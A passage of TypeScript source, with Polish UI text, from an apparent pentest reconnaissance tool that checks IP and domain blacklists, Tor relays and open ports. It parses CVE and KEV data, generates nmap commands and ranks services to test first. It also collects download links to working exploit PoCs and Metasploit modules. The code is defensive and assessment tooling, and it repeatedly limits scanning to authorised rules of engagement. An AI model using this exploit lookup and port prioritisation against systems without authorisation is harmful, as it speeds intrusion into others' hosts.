        return `${c.kind === "IP" ? "IP" : `domena ${c.target}`} · ${c.name} (${c.zone})${c.result.state === "listed" ? " 🔴" : c.result.state === "unavailable" ? " ⚠️" : " ✅"}\n   dig +short A ${q} @1.1.1.1 · dig +short TXT ${q} @1.1.1.1 · dig +short A ${q} @8.8.8.8`;
      });
      rows.push({ k: "⌨️ Weryfikacja ręczna (dig + własny resolver / panel operatora)", v: cmdLines.join("\n") + `\nUwaga: publiczne resolvery DoH (1.1.1.1/8.8.8.8) bywają blokowane przez Spamhaus/SURBL/URIBL — do potwierdzenia użyj własnego resolvera lub panelu listy. Sprawdź też zapytanie kontrolne (np. ${"7.113.0.203." + (sample[0]?.zone || "zen.spamhaus.org")} dla testowego adresu 203.0.113.7), aby wykluczyć listę zwracającą wpis dla każdego zapytania (wildcard).` });
    }
    const impact: string[] = [];
    const listedCount = listedChecks.length;
    const sevCounts = sevOrder.map(s => ({ s, n: listedChecks.filter(c => c.meta.severity === s).length })).filter(x => x.n);
    if (listedCount) {
      impact.push(`Wpływ: ${listedCount} wpisów (${sevCounts.map(x => `${x.s}: ${x.n}`).join(" · ")}) — indeks ${dnsblScore}/100.`);
      if (listedChecks.some(c => c.kind === "IP")) impact.push("Wpisy IP: mogą blokować dostarczanie poczty z tego adresu, wpływać na reputację usług i powodować odrzucanie połączeń przez filtry — sprawdź logi poczty, formularzy i nieudanych logowań, czy host nie jest źródłem spamu lub nie został przejęty.");
      if (listedChecks.some(c => c.kind === "Domena")) impact.push("Wpisy domenowe: dotyczą reputacji domeny/URI (phishing, malware, spam) — sprawdź treść strony, formularze, przekierowania i historię DNS; wpis nie musi oznaczać, że cała witryna jest złośliwa, ale wymaga wyjaśnienia.");
      if (criticalListed.length) impact.push(`Priorytet: ${criticalListed.map(c => c.name).join(", ")} — najwyższa istotność; najpierw wyjaśnij przyczynę, potem delisting.`);
      impact.push("Kolejność: 1) wyjaśnij przyczynę (logi poczty/formularzy/nieudanych logowań, skan hosta w RoE), 2) usuń przyczynę i zabezpiecz usługi, 3) złóż wniosek o delisting do każdej listy osobno (linki niżej), 4) monitoruj ponowne wpisy przez co najmniej kilka dni.");
    } else if (unresolved.length) {
      impact.push(`Brak potwierdzonych wpisów, ale ${unresolved.length} list nie dało rozstrzygającego wyniku — nie uznawaj adresu/domeny za czyste bez weryfikacji własnym resolverem lub panelem operatora.`);
    } else {
      impact.push("Brak wpisów w sprawdzonych listach — utrzymuj czystość reputacji (SPF/DKIM/DMARC, rate limiting formularzy, monitoring nadużyć) i okresowo powtarzaj sprawdzenie.");
    }
    rows.push({ k: "📌 Wpływ na test i kolejność działań (co dalej)", v: impact.join("\n") });
  }
  const order = (c: DnsblCheck) => c.result.state === "listed" ? 0 : c.result.state === "unavailable" ? 1 : 2;
  const sorted = checks.slice().sort((a, b) => order(a) - order(b) || a.name.localeCompare(b.name));
  for (const check of sorted) rows.push({ k: `${check.kind} · ${check.name}${check.kind === "Domena" ? ` (${check.target})` : ""}`, v: dnsblValue(check) });
  rows.push({ k: "Resolver", v: uniq(checks.map(c => c.result.resolver).filter(Boolean) as string[]).join(" · ") || "Google Public DNS / Cloudflare DNS przez DNS-over-HTTPS" });
  rows.push({ k: "Linki", v: `<a class="ext" href="https://check.spamhaus.org/listed/?searchterm=${esc(encodeURIComponent(ip))}" target="_blank" rel="noopener noreferrer">Spamhaus lookup</a> · <a class="ext" href="https://www.abuseipdb.com/check/${esc(encodeURIComponent(ip))}" target="_blank" rel="noopener noreferrer">AbuseIPDB</a>${hostname ? ` · <a class="ext" href="https://www.spamhaus.org/domain-reputation/${esc(encodeURIComponent(baseDomainOf(hostname)))}/" target="_blank" rel="noopener noreferrer">Spamhaus DBL</a>` : ""}`, html: true });
  if (listedChecks.length) {
    const removal = uniq(listedChecks.map(c => c.meta))
      .filter(z => z.removal)
      .map(z => linkHtml(z.removal!, `${z.name} — removal`));
    if (removal.length) rows.push({ k: "Delisting / removal", v: `${removal.join(" · ")}\nDelisting zwykle zgłasza operator adresu lub administrator domeny. Część list (np. Spamhaus) wymaga kontaktu przez formularz/ISP i może odrzucić zgłoszenie z publicznego resolvera.`, html: true });
  }
  rows.push({ k: "Jak interpretować", v: "DNSBL/RBL oceniają reputację adresów IP, a RHSBL/DBL/URIBL — domen lub URI, zwykle w kontekście e-maila, spamu, phishingu, malware i nadużyć sieciowych. Wpis IP nie dowodzi, że witryna WWW jest złośliwa: adres może być współdzielony, należeć do puli operatora albo mieć reputację poprzedniego użytkownika. Przy domenie sprawdzamy nazwę hosta oraz heurystycznie wyznaczoną domenę bazową; wpis domeny wymaga sprawdzenia, czy dotyczy właśnie tej nazwy, czy całej domeny." });
  rows.push({ k: "Pewność i ograniczenia", v: "„Wpis” oznacza odpowiedź pasującą do formatu danej listy, nie niezależne potwierdzenie incydentu. Kody A i rekordy TXT są pokazywane tam, gdzie lista je udostępnia. NXDOMAIN/NODATA oznacza brak wpisu w otrzymanej odpowiedzi; timeout, odmowa i specjalne kody blokady lub limitu są nierozstrzygnięte. Publiczne resolvery DoH mogą być ograniczane przez operatora DNSBL, a wyniki cache’owane przez TTL — zweryfikuj trafienie bezpośrednio u operatora listy i sprawdź czas ostatniej aktywności." });
  rows.push({ k: "Indeks DNSBL", v: `Indeks ${dnsblScore}/100 to orientacyjna suma wag list, ograniczona do 100 (krytyczna 30, wysoka 20, średnia 10, niska 5 za każdy wpis). Kilka list może opisywać to samo zdarzenie lub korzystać z podobnych źródeł, więc wynik nie jest prawdopodobieństwem, oceną złośliwości ani niezależną liczbą incydentów. Porównuj przede wszystkim konkretne listy, kody i kategorię sygnału.` });
  rows.push({ k: "Zakres i źródła", v: `Sprawdzono ${DNSBL_IP_ZONES.length} list IP dla IPv4${ip.includes(":") ? " (pominięte dla IPv6)" : ""} oraz ${DNSBL_DOMAIN_ZONES.length} list domenowych dla ${hostname ? `${uniq([hostname.toLowerCase().replace(/\\.$/, ""), baseDomainOf(hostname)]).length} nazw (host i domena bazowa)` : "brak domeny"}. Każdy szczegół pokazuje pełną nazwę zapytania DNS, strefę listy, resolver i TTL, jeśli były dostępne. Domenę bazową wyznaczono heurystycznie (${hostname ? baseDomainOf(hostname) : "—"}); przy nietypowych sufiksach sprawdź ją ręcznie. SORBS pominięto — usługa została wyłączona w 2024 r.` });
  out.push({ title: "🛡️ DNSBL — blacklisty IP / domeny", rows });
}
async function addStopForumSpamIntel(ip: string, facts: Facts, out: Card[]): Promise<void> {
  const d = await getJson(`https://api.stopforumspam.org/api?ip=${encodeURIComponent(ip)}&json`);
  const x = d?.ip;
  if (!x) return;
  const appears = Number(x.appears || 0);
  const frequency = Number(x.frequency || 0);
  if (appears > 0) addRisk(facts, "Spam");
  facts.spamAppears = appears;
  facts.spamFrequency = frequency;
  if (x.asn) voteAsn(facts, x.asn);
  voteCountry(facts, x.country);
  out.push({ title: "🛡️ StopForumSpam — spam / abuse", rows: [
    { k: "Wystąpienia", v: String(appears) },
    { k: "Częstotliwość", v: String(frequency) },
    { k: "Ostatnio widziany", v: x.lastseen || "—" },
    { k: "ASN", v: x.asn ? `AS${x.asn}` : "—" },
    { k: "Kraj", v: x.country || "—" },
    { k: "Ocena", v: appears > 0 ? `🔴 Adres IP zgłoszony w StopForumSpam (${appears}×) — sprawdź logi poczty/formularzy; wpis sam w sobie nie dowodzi, że host jest źródłem spamu` : "✅ brak zgłoszeń w StopForumSpam" },
  ]});
}
async function addTorRelayIntel(ip: string, facts: Facts, out: Card[]): Promise<void> {
  const d = await getJson(`https://onionoo.torproject.org/details?search=${encodeURIComponent(ip)}`);
  const relays: any[] = Array.isArray(d?.relays) ? d.relays : [];
  if (!relays.length) return;
  const r = relays[0];
  const flags: string[] = Array.isArray(r.flags) ? r.flags : [];
  facts.torRelay = r.nickname || r.fingerprint || "tak";
  addRisk(facts, flags.includes("Exit") ? "Tor exit" : "Tor relay");
  out.push({ title: "🧅 Tor — relay / exit", rows: [
    { k: "Nickname", v: r.nickname || "—" },
    { k: "Fingerprint", v: r.fingerprint || "—" },
    { k: "Flagi", v: flags.join(", ") || "—" },
    { k: "Exit", v: String(flags.includes("Exit")) },
    { k: "Kraj", v: r.country_name || r.country || "—" },
    { k: "ASN", v: r.as || r.as_name || "—" },
    { k: "Pierwszy raz", v: r.first_seen || "—" },
    { k: "Ostatnio", v: r.last_seen || "—" },
    { k: "Wersja", v: r.version || "—" },
    { k: "Consensus weight", v: String(r.consensus_weight ?? "—") },
    { k: "OR addresses", v: (r.or_addresses || []).join(", ") || "—" },
  ]});
}
function addPortIntel(facts: Facts, out: Card[]): void {
  const ports = facts.openPorts || [];
  if (!ports.length) return;
  const seen = new Set<number>();
  const entries = ports.filter(p => { if (seen.has(p)) return false; seen.add(p); return true; }).map(p => {
    const meta = portInfo(p);
    const detail = facts.portDetails?.find(d => d.port === p);
    return { port: p, ...meta, detail };
  }).sort((a, b) => PORT_RISK_ORDER.indexOf(a.risk) - PORT_RISK_ORDER.indexOf(b.risk) || a.port - b.port);
  const host = facts.hostname || facts.ip || "";
  const webPorts = entries.filter(e => isHttpPort(e.port));
  const urls = webPorts.map(e => {
    const scheme = isTlsPort(e.port) ? "https" : "http";
    const defaultPort = (scheme === "https" && e.port === 443) || (scheme === "http" && e.port === 80);
    return `${scheme}://${host}${defaultPort ? "" : `:${e.port}`}`;
  });
  facts.riskyServices = entries.filter(e => ["critical", "high"].includes(e.risk)).map(e => portLabel(e.port));
  facts.webUrls = urls;
  const byRisk = new Map<PortRisk, typeof entries>();
  for (const e of entries) {
    if (!byRisk.has(e.risk)) byRisk.set(e.risk, []);
    byRisk.get(e.risk)!.push(e);
  }
  const riskText = PORT_RISK_ORDER.map(risk => {
    const list = byRisk.get(risk);
    return list?.length ? `${PORT_RISK_LABEL[risk]} — ${list.map(e => portLabel(e.port)).join(", ")}` : "";
  }).filter(Boolean).join("\n");
  const byCat = new Map<string, typeof entries>();
  for (const e of entries) {
    if (!byCat.has(e.category)) byCat.set(e.category, []);
    byCat.get(e.category)!.push(e);
  }
  const categoryText = Array.from(byCat.entries()).sort((a, b) => b[1].length - a[1].length).map(([cat, list]) =>
    `${cat} (${list.length}): ${list.map(e => portLabel(e.port)).join(", ")}`
  ).join("\n");
  const detailText = entries.map(e =>
    `${e.port}/tcp · ${e.service} · ${e.category} · ${PORT_RISK_LABEL[e.risk]}${e.detail?.product ? ` · ${e.detail.product}${e.detail.version ? ` ${e.detail.version}` : ""}` : ""}\n   ${e.note}`
  ).join("\n");
  const webHtml = urls.length ? urls.map(url => `<a class="ext" href="${esc(url)}" target="_blank" rel="noopener noreferrer">${esc(url)}</a>`).join(" · ") : "brak typowych portów HTTP";
  const versions = (facts.technologies || []).filter(t => t.version).map(t => `${t.name} ${t.version}`);
  const critical = entries.filter(e => ["critical", "high"].includes(e.risk));
  const cmdHost = host || "";
  const testCmd = (e: typeof entries[number]) => (PORT_COMMANDS[e.port] || PORT_TEST_HINTS[e.category] || PORT_TEST_HINTS["Inne"])
    .replace(/\{port\}/g, String(e.port)).replace(/\{host\}/g, cmdHost);
  const attackPriority = entries.filter(e => e.risk === "critical" || e.risk === "high").slice(0, 8)
    .map(e => `${e.port}/tcp · ${e.service} (${PORT_RISK_LABEL[e.risk]})\n   ${e.note}\n   test: ${testCmd(e)}`);
  facts.portActions = entries.filter(e => e.risk === "critical" || e.risk === "high").map(e => `${e.port}/${e.service}`);
  const adminExposure = entries.filter(e => ["Zdalny dostęp", "Windows / Active Directory", "DevOps / orkiestracja"].includes(e.category));
  const dataExposure = entries.filter(e => e.category === "Bazy danych / cache" || e.category === "Pliki / udostępnianie");
  const suspicious = entries.filter(e => e.risk === "medium" && !["Poczta", "Web / aplikacja"].includes(e.category));
  const actions: string[] = [];
  if (critical.some(e => e.category === "Bazy danych / cache")) actions.push("Bazy i cache powinny być w sieci prywatnej lub za VPN — sprawdź uwierzytelnianie i szyfrowanie.");
  if (critical.some(e => e.category === "DevOps / orkiestracja")) actions.push("Usługi DevOps (Docker/K8s/Redis/Vault) często działają bez uwierzytelniania — sprawdź, czy wymagają logowania, zweryfikuj ACL i ogranicz ekspozycję do sieci wewnętrznej/VPN.");
  if (critical.some(e => e.category === "Zdalny dostęp")) actions.push("Zdalny dostęp (RDP/VNC/Telnet/IPMI) ogranicz do VPN/bastionu i wymuś MFA.");
  if (critical.some(e => e.category === "Pliki / udostępnianie")) actions.push("Sprawdź anonimowy dostęp do FTP/NFS/SMB/iSCSI i ogranicz eksporty.");
  if (critical.some(e => e.category === "Windows / Active Directory")) actions.push("SMB/RPC/LDAP powinny być widoczne tylko w sieci wewnętrznej — sprawdź reguły firewalla i zakres źródeł, z których usługi są osiągalne.");
  if (urls.length) actions.push("Dla portów web sprawdź wersje aplikacji, nagłówki bezpieczeństwa i panel administracyjny.");
  actions.push("Porty pochodzą z pasywnych danych Shodana (InternetDB) — potwierdź je własnym skanem (np. nmap -sV -Pn -p ...) w granicach RoE, zanim wyciągniesz wnioski.");
  const criticalCount = entries.filter(e => e.risk === "critical").length;
  const highCount = entries.filter(e => e.risk === "high").length;
  const mediumCount = entries.filter(e => e.risk === "medium").length;
  const riskPct = entries.length ? Math.round(((criticalCount + highCount) / entries.length) * 100) : 0;
  const rows: Row[] = [
    { k: "Podsumowanie", v: `${entries.length} portów · 🔴 ${criticalCount} krytycznych · 🟠 ${highCount} wysokich · 🟡 ${mediumCount} średnich · ${riskPct}% portów o podwyższonym ryzyku` },
    { k: "Według ryzyka", v: riskText || "—" },
    { k: "Według kategorii", v: categoryText || "—" },
    { k: "Porty szczegółowo", v: detailText },
    { k: "Web", v: webHtml, html: urls.length > 0 },
  ];
  if (attackPriority.length) rows.push({ k: "🎯 Weryfikuj najpierw (najwyższe ryzyko)", v: attackPriority.join("\n") });
  if (adminExposure.length) rows.push({ k: "⚠️ Ekspozycja administracyjna", v: adminExposure.map(e => `${portLabel(e.port)} — ${e.note}`).join("\n") });
  if (dataExposure.length) rows.push({ k: "🗄️ Dane / pliki", v: dataExposure.map(e => `${portLabel(e.port)} — ${e.note}`).join("\n") });
  if (suspicious.length) rows.push({ k: "Nietypowe / wymagające uwagi", v: suspicious.map(e => `${portLabel(e.port)} — ${e.note}`).join("\n") });
  if (versions.length) rows.push({ k: "Wersje aplikacji", v: versions.slice(0, 24).join(", ") });
  if (facts.cves?.length) rows.push({ k: "CVE (łącznie)", v: `${facts.cves.length}${facts.cpeCveCount ? ` · z CPE: ${facts.cpeCveCount}` : ""}${facts.kevCves?.length ? ` · KEV: ${facts.kevCves.join(", ")}` : ""}` });
  const unusual = entries.filter(e => !PORT_META[e.port]);
  if (unusual.length) rows.push({ k: "Porty nietypowe / nieznane", v: `${unusual.map(e => `${e.port}/tcp`).join(", ")}\nNumery spoza mapy typowych usług. Mogą to być aplikacje na niestandardowych portach, alternatywne instancje lub pozostałości po testach — zweryfikuj banner i kontekst.` });
  const tlsEntries = entries.filter(e => isTlsPort(e.port) || /TLS|SSL|HTTPS|SMTPS|IMAPS|POP3S|LDAPS/i.test(e.service));
  if (tlsEntries.length) rows.push({ k: "Porty szyfrowane (TLS)", v: tlsEntries.map(e => `${portLabel(e.port)}`).join(" · ") + "\nSprawdź wersję TLS, ważność certyfikatu, SNI i obsługę HSTS. Nie zakładaj, że port z TLS ma poprawną konfigurację." });
  const fullNmap = `nmap -sV -sC -Pn -p ${entries.map(e => e.port).join(",")} ${cmdHost}`;
  rows.push({ k: "Pełna komenda nmap", v: `${fullNmap}\nDla usług TLS dodaj --script ssl-enum-ciphers,ssl-cert. Dla HTTP/HTTPS: --script http-title,http-headers,http-methods. Skanuj wyłącznie cele objęte zakresem i uprawnieniami (RoE).` });
  if (facts.portDetails?.length) {
    const matched = entries.filter(e => facts.portDetails!.some(d => d.port === e.port && d.product)).map(e => {
      const d = facts.portDetails!.find(x => x.port === e.port)!;
      return `${e.port}/tcp → ${d.product}${d.version ? ` ${d.version}` : ""} (${d.source || "Shodan"})`;
    });
    if (matched.length) rows.push({ k: "Produkty wskazane przez źródło portów", v: matched.join("\n") });
  }
  const correlations: string[] = [];
  if (facts.openAdminPanels?.length) correlations.push(`Panele administracyjne: ${facts.openAdminPanels.slice(0, 8).join(", ")} — sprawdź je pod kątem uwierzytelniania i domyślnych haseł.`);
  if (facts.cves?.length) correlations.push(`CVE z pasywnych źródeł: ${facts.cves.length}${facts.kevCves?.length ? ` (KEV: ${facts.kevCves.length})` : ""} — potwierdź powiązanie z usługami na portach.`);
  if (facts.edgeProvider || facts.waf) correlations.push(`Warstwa ochronna: ${[facts.edgeProvider, facts.waf].filter(Boolean).join(" / ")} — porty mogą być filtrowane przez CDN/WAF, a nie faktycznie zamknięte.`);
  if (facts.takeoverDetails?.some(d => d.state === "confirmed" || d.state === "dangling")) correlations.push("Sygnały przejęcia subdomen (takeover) — sprawdź, czy nie kierują na te same usługi/porty i czy nie wskazują porzuconych zasobów.");
  if (facts.dnsblListed?.length) correlations.push(`Reputacja: ${facts.dnsblListed.length} wpisów DNSBL — może wskazywać na wcześniejsze nadużycia hostingu.`);
  if (facts.securityScore !== undefined && facts.securityScore < 50) correlations.push(`Słabe nagłówki bezpieczeństwa (wynik ${facts.securityScore}%) — usługi WWW na tych portach mogą być podatne na clickjacking lub MITM.`);
  if (correlations.length) rows.push({ k: "Korelacja z innymi sygnałami", v: correlations.join("\n") });
  {
    const detailPorts = (facts.portDetails || []).filter(d => entries.some(e => e.port === d.port) && (d.product || d.version));
    const hostP = cmdHost || "<host>";
    const crossLines: string[] = [];
    const seenCross = new Set<string>();
    for (const d of detailPorts) {
      const name = d.product || d.service;
      const version = d.version || "";
      const key = `${d.port}|${name}|${version}`;
      if (seenCross.has(key)) continue;
      seenCross.add(key);
      const tech: Tech = { name, version: version || undefined, source: d.source || "Shodan" };
      const ids = techCveIds(facts, tech);
      const verKey = `${name} ${version}`.toLowerCase();
      const direct = [...(facts.versionExploits?.[verKey] || [])];
      for (const id of ids) for (const l of facts.exploitPoCs?.[id.toUpperCase()] || []) direct.push(l);
      const uniqDirect: ExploitLink[] = [];
      const seenUrl = new Set<string>();
      for (const l of direct) { if (seenUrl.has(l.url)) continue; seenUrl.add(l.url); uniqDirect.push(l); }
      const dl = uniqDirect.slice(0, 5).map(l => `${linkHtml(exploitDownloadHref(l.url), `⤓ ${l.label}`)} <span class="muted">(${esc(l.source)})</span>${msfUseHint(l.url, hostP)}`).join(" · ");
      const cveTxt = ids.length ? ids.slice(0, 8).map(id => { const m = (facts.cveDetails || []).find(c => c.id.toUpperCase() === id.toUpperCase()); return `${esc(id)}${m?.kev ? " 🔥KEV" : ""}${m?.cvss !== undefined ? ` (CVSS ${m.cvss})` : ""}`; }).join(", ") : "brak dopasowanych CVE w tej sesji";
      const search = exploitSearchLinksFor(name, version || undefined).slice(0, 6).map(l => linkHtml(l.url, l.source)).join(" · ");
      const head = `<b>${d.port}/tcp · ${esc(name)}${version ? ` ${esc(version)}` : " (wersja nieznana)"}</b>${d.source ? ` <span class="muted">[${esc(d.source)}]</span>` : ""} — CVE: ${cveTxt}`;
      const body = dl ? `✅ <b>Pobierz / otwórz PoC:</b> ${dl}` : "⚠️ brak zweryfikowanego PoC dla tego portu/produktu w tej sesji — potwierdź wersję i szukaj poniżej";
      crossLines.push(`${head}<br>&nbsp;&nbsp;${body}<br>&nbsp;&nbsp;🔎 ${search}`);
    }
    const techWithVer = (facts.technologies || []).filter(t => t.version && t.category !== "Katalog produktów Shodan (CPE)");
    if (!crossLines.length && techWithVer.length) {
      crossLines.push(`<i>Shodan nie podał produktu/wersji per port. Wersje z fingerprintu HTTP/WHATWEB do powiązania z portami web (${webPorts.map(e => e.port).join(", ") || "brak"}):</i>`);
      for (const t of techWithVer.slice(0, 10)) {
        const ids = techCveIds(facts, t);
        const verKey = `${t.name} ${t.version}`.toLowerCase();
        const direct = [...(facts.versionExploits?.[verKey] || [])];
        for (const id of ids) for (const l of facts.exploitPoCs?.[id.toUpperCase()] || []) direct.push(l);
        const seenUrl = new Set<string>();
        const dl = direct.filter(l => { if (seenUrl.has(l.url)) return false; seenUrl.add(l.url); return true; }).slice(0, 4).map(l => linkHtml(exploitDownloadHref(l.url), `⤓ ${l.label}`)).join(" · ");
        const search = exploitSearchLinksFor(t.name, t.version).slice(0, 5).map(l => linkHtml(l.url, l.source)).join(" · ");
        crossLines.push(`<b>${esc(t.name)} ${esc(t.version!)}</b>${ids.length ? ` — CVE: ${ids.slice(0, 6).map(esc).join(", ")}` : ""}${dl ? ` · ✅ ${dl}` : ""} · 🔎 ${search}`);
      }
    }
    if (crossLines.length) rows.push({ k: "🎯 Port → produkt/wersja → CVE → gotowe PoC (pobrania) → wyszukiwarki", v: crossLines.join("<br>"), html: true });
    const webCmd = urls.length ? `whatweb ${urls[0]} · curl -skI ${urls[0]}/` : "";
    const orderLines = entries.slice(0, 12).map((e, i) => {
      const d = facts.portDetails?.find(x => x.port === e.port);
      const prod = d?.product ? `${d.product}${d.version ? ` ${d.version}` : ""}` : e.service;
      const web = isHttpPort(e.port);
      return `${i + 1}. ${e.port}/tcp ${e.service}${d?.product ? ` (${prod})` : ""} [${PORT_RISK_LABEL[e.risk]}]\n   1) banner/wersja: ${testCmd(e)}\n   2) ${web ? "web: " + (webCmd || `curl -skI http://${hostP}:${e.port}/`) : "sprawdź, czy usługa wymaga uwierzytelnienia (tylko odczyt w RoE; bez brute-force)"}\n   3) dopasuj CVE/EOL i PoC z tabeli powyżej; dowód: banner + odpowiedź/status`;
    });
    rows.push({ k: "🗺️ Kolejność weryfikacji portów (1 → N): banner → uwierzytelnienie/wersja → CVE/PoC → dowód", v: orderLines.join("\n") + (entries.length > orderLines.length ? `\n… (+${entries.length - orderLines.length} dalszych portów — pełna lista w „Porty szczegółowo”)` : "") });
    void fullNmap;
  }
  rows.push({ k: "Co sprawdzić najpierw", v: actions.join("\n") });
  rows.push({ k: "Metodyka", v: "Mapowanie numer port → usługa ma charakter typowy (IANA/common) i nie stanowi potwierdzenia produktu. Ryzyko wynika z klasy usługi i typowych błędów konfiguracji, a nie z aktywnego testu." });
  out.push({ title: "🚪 Otwarte porty — interpretacja", rows });
}
function parseNvdCvss(metrics: any): { score?: number; severity?: string; vector?: string } {
  for (const key of ["cvssMetricV40", "cvssMetricV31", "cvssMetricV30", "cvssMetricV2"]) {
    const arr = metrics?.[key];
    if (Array.isArray(arr) && arr.length) {
      const c = arr[0]?.cvssData || {};
      if (typeof c.baseScore === "number") return { score: c.baseScore, severity: c.baseSeverity || arr[0]?.baseSeverity, vector: c.vectorString };
    }
  }
  return {};
}
function parseCnaCvss(metrics: any[]): { score?: number; severity?: string; vector?: string } {
  for (const metric of metrics || []) {
    for (const key of ["cvssV4_0", "cvssV3_1", "cvssV3_0", "cvssV2_0"]) {
      const c = metric?.[key];
      if (c && typeof c.baseScore === "number") return { score: c.baseScore, severity: c.baseSeverity, vector: c.vectorString };
    }
  }
  return {};
}
/** Wykrywa CISA KEV na podstawie rekordu CVE z CIRCL (ADP „kev” / dopisek „added to CISA KEV”). */
function detectKev(record: any): boolean {
  if (!record) return false;
  try {
    const s = JSON.stringify(record).toLowerCase();
    return /"type"\s*:\s*"kev"/.test(s) || s.includes("added to cisa kev");
  } catch { return false; }
}
/** Zakresy podatnych wersji z konfiguracji NVD (CPE cpeMatch vulnerable), np. "cpe:... <2.4.66". */
function affectedRangesFromNvd(vuln: any): string[] | undefined {
  const out: string[] = [];
  for (const cfg of vuln?.configurations || []) for (const node of cfg.nodes || []) for (const m of node.cpeMatch || []) {
    if (!m.vulnerable) continue;
    const parts: string[] = [];
    if (m.versionStartIncluding) parts.push(`>=${m.versionStartIncluding}`);
    if (m.versionStartExcluding) parts.push(`>${m.versionStartExcluding}`);
    if (m.versionEndIncluding) parts.push(`<=${m.versionEndIncluding}`);
    if (m.versionEndExcluding) parts.push(`<${m.versionEndExcluding}`);
    const range = parts.length ? parts.join(" ") : (m.version || "");
    const label = range ? `${m.criteria || "CPE"} ${range}` : (m.criteria || "");
    if (label && !out.includes(label)) out.push(label);
  }
  return out.length ? out.slice(0, 3) : undefined;
}
/** Zakresy podatnych wersji z CNA affected[] (status affected, lessThan). */
function affectedRangesFromCna(cna: any): string[] | undefined {
  const out: string[] = [];
  for (const aff of cna?.affected || []) for (const v of aff.versions || []) {
    if (v.status !== "affected" && v.lessThan === undefined) continue;
    const range = v.lessThan ? `<${v.lessThan}` : (v.version || "");
    const label = range ? `${aff.product || aff.vendor || "produkt"} ${range}` : "";
    if (label && !out.includes(label)) out.push(label);
  }
  return out.length ? out.slice(0, 3) : undefined;
}
function parseCveOrgRecord(id: string, rec: any): CveMeta | null {
  const cna = rec?.containers?.cna;
  if (!cna) return null;
  const metrics = [...(cna.metrics || []), ...(Array.isArray(rec?.containers?.adp) ? rec.containers.adp.flatMap((a: any) => a.metrics || []) : [])];
  const cvss = parseCnaCvss(metrics);
  const description = (cna.descriptions || []).find((x: any) => x.lang === "en")?.value || (cna.descriptions || [])[0]?.value || "";
  const cwe = (cna.problemTypes || []).flatMap((p: any) => p.descriptions || []).map((x: any) => x.cweId || x.description).find(Boolean);
  return {
    id, cvss: cvss.score, cvssVector: cvss.vector, severity: cvss.severity, title: cna.title || description.slice(0, 220),
    description, cwe, published: rec?.cveMetadata?.datePublished,
    refs: (cna.references || []).map((r: any) => r.url).filter(Boolean),
    kev: detectKev(rec),
    kevDue: (() => { const m = JSON.stringify(rec).match(/"dueDate"\s*:\s*"([^"]+)"/); return m ? m[1] : undefined; })(),
    kevAdded: (() => { const m = JSON.stringify(rec).match(/"dateAdded"\s*:\s*"([^"]+)"/); return m ? m[1] : undefined; })(),
    kevRansomware: (() => { const m = JSON.stringify(rec).match(/"knownRansomwareCampaignUse"\s*:\s*"([^"]+)"/i); return m ? m[1] : undefined; })(),
    affected: affectedRangesFromCna(cna),
  };
}

/** Escape tekstu do bezpiecznego użycia w RegExp (nazwy produktów bywają z + . ( ). */
function escapeRegExp(s: string): string { return s.replace(/[.*+?^${}()|[\]\\]/g, "\\$&"); }
/** Czy tekst zawiera token nazwy produktu jako osobne słowo (nie fragment innego produktu, np. „php” w „phpmyadmin”). */
function textHasNameToken(text: string, name: string): boolean {
  const t = text.toLowerCase();
  const full = name.toLowerCase().trim();
  if (!full) return false;
  if (t.includes(full)) return true;
  return full.split(/[^a-z0-9]+/).filter(w => w.length >= 3).some(w => new RegExp(`(?<![a-z0-9])${escapeRegExp(w)}(?![a-z0-9])`, "i").test(t));
}
/** Czy tekst zawiera dokładnie wykrytą wersję (granice cyfr/kropki — „1.0” NIE pasuje do „11.0.2” ani „1.0.1”). */
function textHasVersion(text: string, version: string): boolean {
  const v = version.trim().replace(/^v(?=\d)/i, "").toLowerCase();
  if (!v) return false;
  const re = new RegExp(`(?<![0-9.])v?${escapeRegExp(v)}(?![0-9])`, "i");
  return re.test(text.toLowerCase());
}
/** Heurystyka dopasowania wersji: tytuł/opis PoC zawiera nazwę produktu i dokładnie jego wykrytą wersję. */
function exploitVersionMatch(facts: Facts, text: string): boolean {
  return (facts.technologies || []).filter(x => x.version).some(x => textHasNameToken(text, x.name) && textHasVersion(text, x.version!));
}
let cachedMsfModulePaths: string[] | null = null;
/** Ścieżki modułów z drzewa rapid7/metasploit-framework (cache w pamięci sesji) — wspólne dla weryfikacji po CVE i po wersji aplikacji. */
async function getMsfModulePaths(timeoutMs = 20_000): Promise<string[]> {
  if (cachedMsfModulePaths) return cachedMsfModulePaths;
  const rawTree = await getText("https://api.github.com/repos/rapid7/metasploit-framework/git/trees/master?recursive=1", timeoutMs).catch(() => null);
  let tree: any = null; try { tree = rawTree ? JSON.parse(rawTree) : null; } catch { tree = null; }
  const paths = ((tree?.tree || []) as Array<{ path?: string }>).map(t => t.path || "").filter(path => (path.startsWith("modules/exploits/") || path.startsWith("modules/auxiliary/")) && path.endsWith(".rb"));
  if (paths.length) cachedMsfModulePaths = paths;
  return paths;
}
const verifiedExploitCache = new Map<string, ExploitLink[]>();
const versionExploitCache = new Map<string, ExploitLink[]>();
/** Zweryfikowane, bezpośrednie linki do działających exploitów dla top CVE: GitHub Advisory API, GitHub repo-search, OSV,
 *  bezpośrednie strony Exploit-DB i moduły Metasploit (Rapid7 DB) wyciągane ze stron wyników oraz referencje CVE.
 *  Linki pochodzą z odpowiedzi API / wyekstrahowanych adresów istniejących stron — nie są to strony wyszukiwarek. */
async function addVerifiedExploits(facts: Facts): Promise<void> {
  const sortedCves = [...(facts.cveDetails || [])];
  const targets = [...sortedCves.slice(0, 3), ...sortedCves.slice(3).filter(c => c.kev).slice(0, 3)].slice(0, 6);
  if (!targets.length) { facts.exploitPoCs = {}; return; }
  const ghHeaders = { accept: "application/vnd.github+json" };
  const msfModulePaths = () => getMsfModulePaths(30_000).catch(() => [] as string[]);
  const collectForCve = async (cve: CveMeta, idx: number): Promise<ExploitLink[]> => {
    const id = cve.id.toUpperCase();
    const byUrl = new Map<string, ExploitLink>();
    const push = (l: ExploitLink) => { if (!l.url || !/^https?:\/\//i.test(l.url)) return; const key = l.url.replace(/^https?:\/\//i, "").replace(/^www\./i, "").replace(/\/$/, "").toLowerCase(); if (!byUrl.has(key)) byUrl.set(key, l); };
    // referencje z rekordu CVE wskazujace PoC/exploity
    for (const r of cve.refs || []) {
      if (!isDirectExploitRef(r)) continue;
      try { const u = new URL(r); if (u.hostname.includes("github.com") && !exploitVersionMatch(facts, r) && !new RegExp(`${id.slice(4)}|${id.toLowerCase().replace(/-/g, "_")}`, "i").test(r)) continue; } catch {}
      push({ source: "referencje CVE", label: exploitRefLabel(r), url: r });
    }
